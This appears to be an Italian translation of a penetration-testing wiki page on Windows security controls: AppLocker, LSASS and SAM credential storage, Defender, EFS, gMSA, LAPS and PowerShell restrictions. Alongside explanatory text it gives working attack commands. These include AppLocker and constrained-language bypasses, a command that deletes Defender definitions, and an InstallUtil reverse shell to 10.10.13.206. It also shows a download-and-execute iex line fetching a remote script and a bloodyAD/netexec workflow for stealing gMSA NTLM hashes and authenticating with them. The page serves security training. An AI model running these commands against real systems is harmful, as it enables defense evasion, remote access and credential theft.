# <span class="translation-source-anchor" id="windows-security-controls"></span>Controlli di sicurezza di Windows

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>Criteri di AppLocker

Una whitelist di applicazioni è un elenco di applicazioni software o file eseguibili approvati, autorizzati a essere presenti e a essere eseguiti in un sistema. Lo scopo è proteggere l'ambiente da malware dannosi e software non approvati che non soddisfano le specifiche esigenze aziendali di un'organizzazione.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) è la **soluzione Microsoft per la whitelist delle applicazioni** e consente agli amministratori di sistema di controllare **quali applicazioni e file possono essere eseguiti dagli utenti**. Offre un **controllo granulare** su file eseguibili, script, file di Windows Installer, DLL, app in pacchetto e programmi di installazione di app in pacchetto.\
Le organizzazioni spesso **bloccano cmd.exe e PowerShell.exe** e l'accesso in scrittura a determinate directory, **ma tutto questo può essere aggirato**.

### <span class="translation-source-anchor" id="check"></span>Verifica

Controllare quali file/estensioni sono inseriti nella blacklist/whitelist:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

Questo percorso del Registro di sistema contiene le configurazioni e i criteri applicati da AppLocker e consente di esaminare l'insieme di regole attualmente applicato nel sistema:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Elusione

- **Cartelle scrivibili** utili per aggirare i criteri di AppLocker: se AppLocker consente l'esecuzione di qualsiasi elemento all'interno di `C:\Windows\System32` o `C:\Windows`, ci sono **cartelle scrivibili** che puoi usare per **aggirare il blocco**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Anche i binari [**"LOLBAS"**](https://lolbas-project.github.io/) comunemente **considerati attendibili** possono essere utili per aggirare AppLocker.
- **È possibile aggirare anche le regole scritte male**
  - Ad esempio, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, puoi creare ovunque una **cartella chiamata `allowed`** e sarà consentita.
  - Le organizzazioni spesso si concentrano anche sul **blocco dell'eseguibile `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, ma si dimenticano delle **altre** [**posizioni degli eseguibili di PowerShell**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), come `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` o `PowerShell_ISE.exe`.
- **L'applicazione dei criteri alle DLL è abilitata molto raramente** , a causa del carico aggiuntivo che può comportare per il sistema e dei test necessari per assicurarsi che nulla smetta di funzionare. Pertanto, usare **le DLL come backdoor aiuta ad aggirare AppLocker**.
- Puoi usare [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) o [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) per **eseguire codice PowerShell** in qualsiasi processo e aggirare AppLocker. Per ulteriori informazioni, consulta: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Archiviazione delle credenziali

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Gestione account di sicurezza (SAM)

Le credenziali locali sono presenti in questo file; le password sono sottoposte ad hashing.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Autorità di sicurezza locale (LSA) - LSASS

Le **credenziali** (con hash) vengono **salvate** nella **memoria** di questo sottosistema per consentire l'accesso Single Sign-On.\
**LSA** gestisce la **policy di sicurezza** locale (policy delle password, autorizzazioni degli utenti...), l'**autenticazione**, i **token di accesso**...\
LSA è il componente che **verifica** le credenziali fornite nel file **SAM** (per un accesso locale) e **comunica** con il **controller di dominio** per autenticare un utente di dominio.

Le **credenziali** vengono **salvate** all'interno del **processo LSASS**: ticket Kerberos, hash NT e LM, password facilmente decifrabili.

### <span class="translation-source-anchor" id="lsa-secrets"></span>Segreti LSA

LSA può salvare sul disco alcune credenziali:

- Password dell'account computer di Active Directory (controller di dominio irraggiungibile).
- Password degli account dei servizi Windows
- Password delle attività pianificate
- Altro (password delle applicazioni IIS...)

### NTDS.dit

È il database di Active Directory. È presente solo nei controller di dominio.

## <span class="translation-source-anchor" id="defender"></span>Difensore

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) è un antivirus disponibile in Windows 10 e Windows 11 e in alcune versioni di Windows Server. **Blocca** strumenti comuni di penetration testing come **`WinPEAS`**. Tuttavia, esistono modi per **aggirare queste protezioni**.

### <span class="translation-source-anchor" id="check-1"></span>Verifica

Per verificare lo **stato** di **Defender** , puoi eseguire il cmdlet PS **`Get-MpComputerStatus`** (controlla il valore di **`RealTimeProtectionEnabled`** per sapere se è attivo):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Per enumerarlo puoi anche eseguire:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Encrypting File System (EFS)

EFS protegge i file tramite crittografia, utilizzando una **chiave simmetrica** nota come **chiave di crittografia del file (FEK)**. Questa chiave viene crittografata con la **chiave pubblica** dell'utente e memorizzata nel **flusso di dati alternativo** $EFS del file crittografato. Quando è necessario decrittografare il file, si usa la **chiave privata** corrispondente del certificato digitale dell'utente per decrittografare la FEK dal flusso $EFS. Ulteriori dettagli sono disponibili [qui](https://en.wikipedia.org/wiki/Encrypting_File_System).

Gli **scenari di decrittografia senza intervento dell'utente** includono:

- Quando i file o le cartelle vengono spostati in un file system non EFS, come [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), vengono decrittati automaticamente.
- I file crittografati inviati in rete tramite il protocollo SMB/CIFS vengono decrittati prima della trasmissione.

Questo metodo di crittografia consente al proprietario di **accedere in modo trasparente** ai file crittografati. Tuttavia, cambiare semplicemente la password del proprietario e accedere al sistema non consentirà di decrittarli.

**Punti chiave**:

- EFS usa una FEK simmetrica, crittografata con la chiave pubblica dell'utente.
- Per decrittare, si usa la chiave privata dell'utente per accedere alla FEK.
- La decrittazione automatica avviene in condizioni specifiche, ad esempio quando si copia un file in FAT32 o durante la trasmissione in rete.
- Il proprietario può accedere ai file crittografati senza ulteriori passaggi.

### <span class="translation-source-anchor" id="check-efs-info"></span>Verificare le informazioni EFS

Verificare se un **utente** ha **utilizzato** questo **servizio** , controllando se questo percorso esiste:`C:\users\<username>\appdata\roaming\Microsoft\Protect`

Verificare **chi** ha **accesso** al file usando cipher /c \<file>\
Puoi anche usare `cipher /e` e `cipher /d` all'interno di una cartella per **crittografare** e **decrittare** tutti i file

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Decrittare i file EFS

#### <span class="translation-source-anchor" id="being-authority-system"></span>Essere Autorità di sistema

Questo metodo richiede che l'**utente vittima** stia **eseguendo** un **processo** all'interno dell'host. In tal caso, usando una sessione `meterpreter` puoi impersonare il token del processo dell'utente (`impersonate_token` da `incognito`). Oppure puoi semplicemente eseguire `migrate` verso un processo dell'utente.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Conoscere la password dell'utente

La documentazione di Mimikatz spiega come importare il certificato e il materiale della chiave privata dell'utente e decrittare i file protetti con EFS quando si conosce la password.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Account del servizio gestiti di gruppo (gMSA)

Microsoft ha sviluppato gli **account del servizio gestiti di gruppo (gMSA)** per semplificare la gestione degli account di servizio nelle infrastrutture IT. A differenza dei tradizionali account di servizio, che spesso hanno attiva l'impostazione «**Password senza scadenza**», i gMSA offrono una soluzione più sicura e gestibile:

- **Gestione automatica delle password**: i gMSA usano una password complessa di 240 caratteri, che cambia automaticamente in base ai criteri del dominio o del computer. Questo processo è gestito dal servizio di distribuzione delle chiavi (KDC) di Microsoft, eliminando la necessità di aggiornare manualmente le password.
- **Sicurezza migliorata**: questi account sono immuni dai blocchi e non possono essere usati per gli accessi interattivi, il che ne aumenta la sicurezza.
- **Supporto per più host**: i gMSA possono essere condivisi tra più host, il che li rende ideali per i servizi eseguiti su più server.
- **Possibilità di eseguire attività pianificate**: a differenza degli account di servizio gestiti, i gMSA supportano l'esecuzione di attività pianificate.
- **Gestione semplificata degli SPN**: il sistema aggiorna automaticamente il Service Principal Name (SPN) quando cambiano i dettagli sAMaccount o il nome DNS del computer, semplificando la gestione degli SPN.

Le password dei gMSA sono archiviate nella proprietà LDAP _**msDS-ManagedPassword**_ e vengono reimpostate automaticamente ogni 30 giorni dai controller di dominio (DC). Questa password, un blob di dati crittografato noto come [MSDS-MANAGEDPASSWORD_BLOB](https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e), può essere recuperata solo dagli amministratori autorizzati e dai server in cui sono installati i gMSA, garantendo un ambiente sicuro. Per accedere a queste informazioni è necessaria una connessione protetta, ad esempio LDAPS, oppure la connessione deve essere autenticata con «Sealing & Secure».

![Inoltro dell'autenticazione NTLM per recuperare la password di un gMSA](../../images/asd1.png)<sup>[[1]](#references)</sup>

Puoi leggere questa password con [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:**<sup>[[2]](#references)</sup>

```
/GMSAPasswordReader --AccountName jkohler
```

[**Scopri di più nella ricerca originale archiviata**](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/).<sup>[[1]](#references)</sup>

La stessa ricerca spiega come un **attacco di relay NTLM** possa ottenere una **password gMSA** quando il principal inoltrato è autorizzato a leggere `msDS-ManagedPassword`.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-acl-chaining-to-read-gmsa-managed-password-genericall---readgmsapassword"></span>Abuso del concatenamento delle ACL per leggere la password gestita di un gMSA (GenericAll -> ReadGMSAPassword)

In molti ambienti, gli utenti con privilegi limitati possono accedere ai segreti gMSA senza compromettere un controller di dominio, abusando delle ACL degli oggetti configurate in modo errato:<sup>[[3]](#references)</sup>

- A un gruppo che puoi controllare (ad esempio tramite GenericAll/GenericWrite) viene concesso `ReadGMSAPassword` su un gMSA.
- Aggiungendoti a quel gruppo, erediti il diritto di leggere via LDAP il blob `msDS-ManagedPassword` del gMSA e ricavare credenziali NTLM utilizzabili.

Flusso di lavoro tipico:

1) Individua il percorso con BloodHound e contrassegna come Owned i principal che costituiscono il tuo punto d'appoggio. Cerca relazioni come:
   - GroupA dispone di GenericAll su GroupB; GroupB dispone di ReadGMSAPassword su gMSA

2) Aggiungiti al gruppo intermedio che controlli (esempio con bloodyAD):

```bash
bloodyAD --host <DC.FQDN> -d <domain> -u <user> -p <pass> add groupMember <GroupWithReadGmsa> <user>
```

3) Leggi la password gestita del gMSA tramite LDAP e ricava l'hash NTLM. NetExec automatizza l'estrazione di `msDS-ManagedPassword` e la conversione in NTLM:

```bash
# Shows PrincipalsAllowedToReadPassword and computes NTLM automatically
netexec ldap <DC.FQDN> -u <user> -p <pass> --gmsa
# Account: mgtsvc$  NTLM: edac7f05cded0b410232b7466ec47d6f
```

4) Autenticati come gMSA usando l'hash NTLM (non serve la password in chiaro). Se l'account appartiene a Remote Management Users, WinRM funzionerà direttamente:

```bash
# SMB / WinRM as the gMSA using the NT hash
netexec smb   <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
netexec winrm <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
```

Notes:
- Per leggere `msDS-ManagedPassword` tramite LDAP è necessario il sealing (ad esempio LDAPS o sign+seal). Gli strumenti lo gestiscono automaticamente.
- Ai gMSA vengono spesso concessi diritti locali, ad esempio WinRM; verifica l'appartenenza ai gruppi (ad esempio Remote Management Users) per pianificare gli spostamenti laterali.
- Se ti serve solo il blob per calcolare autonomamente l'hash NTLM, consulta la struttura MSDS-MANAGEDPASSWORD_BLOB.

Un altro percorso basato sulle ACL consiste nel concedere un'autorizzazione di scrittura direttamente sull'oggetto gMSA. `msDS-GroupMSAMembership` è il descrittore di sicurezza usato per determinare quali principal possono recuperare la password gestita. Il suo GUID dello schema è `888eedd6-ce04-df40-b462-b8a50e41ba38`. Un ACE `WriteProperty` esatto su quell'attributo, assegnato a un gruppo sotto il tuo controllo, può essere una possibile soluzione per modificare l'elenco dei lettori; è diverso dall'essere già incluso tra i lettori. Prima di considerare utilizzabile questo percorso, verifica l'intera DACL, gli ACE di negazione e quelli ereditati, nonché le autorizzazioni effettive. Una nuova appartenenza a un gruppo richiede anche un token o una sessione aggiornati prima di tentare di leggere una password.<sup>[[7]](#references)</sup>



## LAPS

La **Local Administrator Password Solution (LAPS)**, scaricabile da [Microsoft](https://www.microsoft.com/en-us/download/details.aspx?id=46899), consente di gestire le password degli account Administrator locali. Queste password, **randomizzate**, univoche e **modificate regolarmente**, vengono archiviate centralmente in Active Directory. L'accesso a queste password è limitato agli utenti autorizzati tramite ACL. Con autorizzazioni sufficienti è possibile leggere le password di amministratore locale.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Modalità linguaggio con restrizioni di PS

La [**modalità linguaggio con restrizioni**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) di PowerShell **blocca molte delle funzionalità** necessarie per usare PowerShell in modo efficace, ad esempio impedendo l'uso di oggetti COM, consentendo solo tipi .NET approvati, flussi di lavoro basati su XAML, classi PowerShell e altro ancora.

### <span class="translation-source-anchor" id="check-2"></span>**Verifica**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Elusione

```bash
#Easy bypass
Powershell -version 2
```

Nelle versioni attuali di Windows, questa tecnica di bypass non funziona più, ma puoi usare [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Per compilarlo, potrebbe essere necessario** **fare** _**Aggiungi riferimento**_ -> _Esplora_ ->_Esplora_ -> aggiungere `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` e **modificare il progetto impostandolo su .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Bypass diretto:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Shell inversa:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Puoi usare [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) o [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) per **eseguire codice PowerShell** in qualsiasi processo e aggirare la modalità con restrizioni. Per ulteriori informazioni, consulta: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Criteri di esecuzione di PS

Per impostazione predefinita, è impostato su **restricted.** Modi principali per aggirare questi criteri:

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Puoi trovare altro [qui](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Interfaccia SSPI (Security Support Provider Interface)

È l'API che può essere usata per autenticare gli utenti.

SSPI seleziona un protocollo di autenticazione appropriato per due macchine che comunicano, preferendo Kerberos quando disponibile. Questi protocolli sono implementati dai Security Support Provider (SSP), installati come DLL in Windows; entrambi i peer devono supportare il provider negoziato.

### <span class="translation-source-anchor" id="main-ssps"></span>Principali SSP

- **Kerberos**: quello preferito
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** e **NTLMv2**: per motivi di compatibilità
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: server Web e LDAP, password sotto forma di hash MD5
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL e TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: viene usato per negoziare il protocollo da usare (Kerberos o NTLM; Kerberos è quello predefinito)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>La negoziazione può proporre diversi metodi oppure uno solo.

<a id="uac"></a>

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Controllo dell'account utente

[Il Controllo dell'account utente (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) è una funzionalità che abilita una **richiesta di consenso per le attività con privilegi elevati**.


{{#ref}}
uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Relaying per gMSA – cube0x0 (Internet Archive)](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)
- [2] [Lettore di password GMSA](https://github.com/rvazarkar/GMSAPasswordReader)
- [3] [HTB Sendai – 0xdf: gMSA tramite concatenazione dei diritti su WinRM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [4] [darthsidious – Come aggirare AppLocker e la modalità di linguaggio vincolato di PowerShell](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [5] [NetSPI – 15 modi per aggirare i criteri di esecuzione di PowerShell](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [6] [howto ~ decrittare file EFS](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [7] [Microsoft - attributo ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)

{{#include ../../banners/hacktricks-training.md}}
